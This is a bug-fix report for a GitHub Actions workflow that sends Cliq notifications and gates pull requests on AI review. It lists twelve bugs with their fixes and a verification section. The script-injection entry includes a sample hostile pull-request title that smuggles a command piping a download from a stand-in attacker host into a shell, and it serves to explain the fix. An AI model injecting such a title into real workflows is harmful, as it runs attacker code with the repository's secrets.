# Issue Fixes for `.github/workflows/blank.yml`

The `main` branch of this repository holds one real piece of code: the "Communicating with Cliq" workflow
(`.github/workflows/blank.yml`, the Cliq notifier plus AI pull-request review gate). This change fixes the
bugs found in it by review.

## How to apply

The token used to prepare this change could not write to `.github/workflows/` (GitHub needs the separate
`workflow` permission for that), so the fix is delivered as a patch. It applies cleanly to `main`:

```bash
git checkout main && git pull
git apply docs/issue-fixes/blank-yml.patch      # or: git apply --check first
```

The patched file is the one that was tested (see *Verification*). After applying, this `docs/issue-fixes/`
folder can be deleted.

## What was wrong

| # | Bug | Effect | Fix |
|---|---|---|---|
| 1 | **Script injection.** `Debug PR metadata for AI review` pasted `${{ github.event.pull_request.title }}` (and other event text) into a `run:` script of a `pull_request_target` job whose environment holds `PROJECT_TOKEN`, `ENDPOINT` and `AI_REVIEW_TOKEN`. | A pull request titled `x"; curl evil.example \| sh #` runs that command with the job's secrets (actionlint flags it too). | Event values go through `env:` and are only expanded by the shell as data. The title is printed with control characters removed so it cannot forge `::workflow-commands::`. The debug step that pasted the webhook endpoint into a script now uses `env:` as well. |
| 2 | **Organisation owners were never detected.** The owner type was parsed with `sed` for `"type":"..."` from `https://api.github.com/users/<owner>`, but the API pretty-prints (`"type": "Organization"`), and the call was unauthenticated (60 requests/hour per shared runner address). | `owner_type` was always empty, so organisation-owned projects were always queried as `user(...)` and the project lookup failed. | The type comes from the event payload (`github.event.repository.owner.type`); the fallback is an authenticated call parsed with `jq`. |
| 3 | **"Already in the project" false positive.** `grep -q "$project_id"` matched any longer id that contained it. | A PR could be skipped when it was in a different project whose id starts with the same characters. | Exact comparison of project ids with `jq`. |
| 4 | **Hand-built JSON.** GraphQL bodies were assembled by string concatenation (`"projectNumber":'"$number"'`). | An empty or non-numeric `PROJECT_NUMBER` produced invalid JSON; values with quotes would break or alter the request. | Bodies are built with `jq -n --arg/--argjson`; `PROJECT_NUMBER` must be a whole number or the step warns and skips. |
| 5 | **Project steps ran when project mode is off.** `Debug GitHub project lookup` and `Ensure PR is in Project table` ran on every PR although the header says projects are only used when `CLIQ_THREAD_STORAGE_MODE=project`. | Unneeded API calls with an empty token, noisy warnings. | Both steps only run when `CLIQ_THREAD_STORAGE_MODE == 'project'`. |
| 6 | **A failing `AI Review Gate` check on every PR when AI review is off.** `Ensure AI Review Gate check is reported` ignored `AI_REVIEW_ENABLED`, waited about a minute, then created a failing check. The header promises "its checks are skipped entirely". | Every PR opened or updated gets a failing required check when `AI_REVIEW_ENABLED` is not `true`. | The step requires `AI_REVIEW_ENABLED == 'true'`. |
| 7 | **The safeguard did not run after an earlier failure.** It had no `!cancelled()`, so when the token/provider step failed the required check was simply never reported. | The PR waits forever for a check that will never arrive, instead of visibly failing. | `!cancelled() &&` added: after a failure the strict failing check is created. |
| 8 | **Wrong failure comment.** `Comment PR on Cliq failure` runs on any earlier failure but always said `Reason: bot_not_member`. | Misleading: a missing token or bad webhook was reported as a bot membership problem. | Neutral message with a link to the workflow run and the common causes. |
| 9 | **Deleted forks were treated as same-repo PRs.** The guard read `head.repo.fork`, which is empty when the fork was deleted. | The write steps ran and failed. | The guard compares `head.repo.full_name` with the repository (empty counts as foreign). |
| 10 | **Retired default model.** The Claude default `claude-3-5-sonnet-latest` has been retired by Anthropic. | AI review with `AI_REVIEW_SERVICE=claude` and no model set fails at the provider. | Default is now `claude-sonnet-4-5`. |
| 11 | **Model name not trimmed or checked.** A model with spaces was sent as is and, for Gemini, put into the URL path. | `" gpt-4.1 "` fails; `../x` changes the request path. | Trimmed, then restricted to letters, digits, `.`, `_`, `-`, `:` (with a PR comment explaining). |
| 12 | **Messages pointed at the wrong places.** They said to edit `CliqConnector.yml` and add a *repository* secret, but the settings are repository variables and the secret must live in the `cliq-production` environment. | Following the advice does not fix anything. | Messages name the repository variable and the environment secret. |

## Verification

* `actionlint` on the workflow: the script-injection finding is gone; only informational `SC2016` notes remain, for GraphQL `$variables` that are deliberately inside single quotes.
* The changed `run:` scripts were executed against fake `curl` and `gh` commands. Organisation and user owners, a PR already in the project, the `PVT_10` / `PVT_1` substring case, a missing project, a non-numeric `PROJECT_NUMBER`, a failing add, the fallback owner lookup (with GitHub's pretty-printed JSON), every AI-provider case (missing token, bad service, defaults for each provider, padded model, slash and space in the model, fine-tune ids), the fork guard (same repository, fork, deleted fork) and the failure comment all behave as described.
* The same scenarios were run against the **original** scripts: organisation owners were queried as users, the substring case wrongly reported "already exists", a PR title really did execute a command, and the deleted-fork guard answered `skip_write=false`.
* The workflow itself could not be run on GitHub Actions from here (no secrets, no Cliq endpoint).

## Noted, not changed

* `Integrations-dev/GitHub-Informer@v2` is a mutable tag, used in a job that holds secrets: pin it to a commit SHA.
* `AI_REVIEW_ENABLED` is compared case-sensitively (`true`); `True` disables the review without a message.
* `anand` and `test.ds` at the repository root are stray test files (`test.ds` contains only a redacted placeholder).
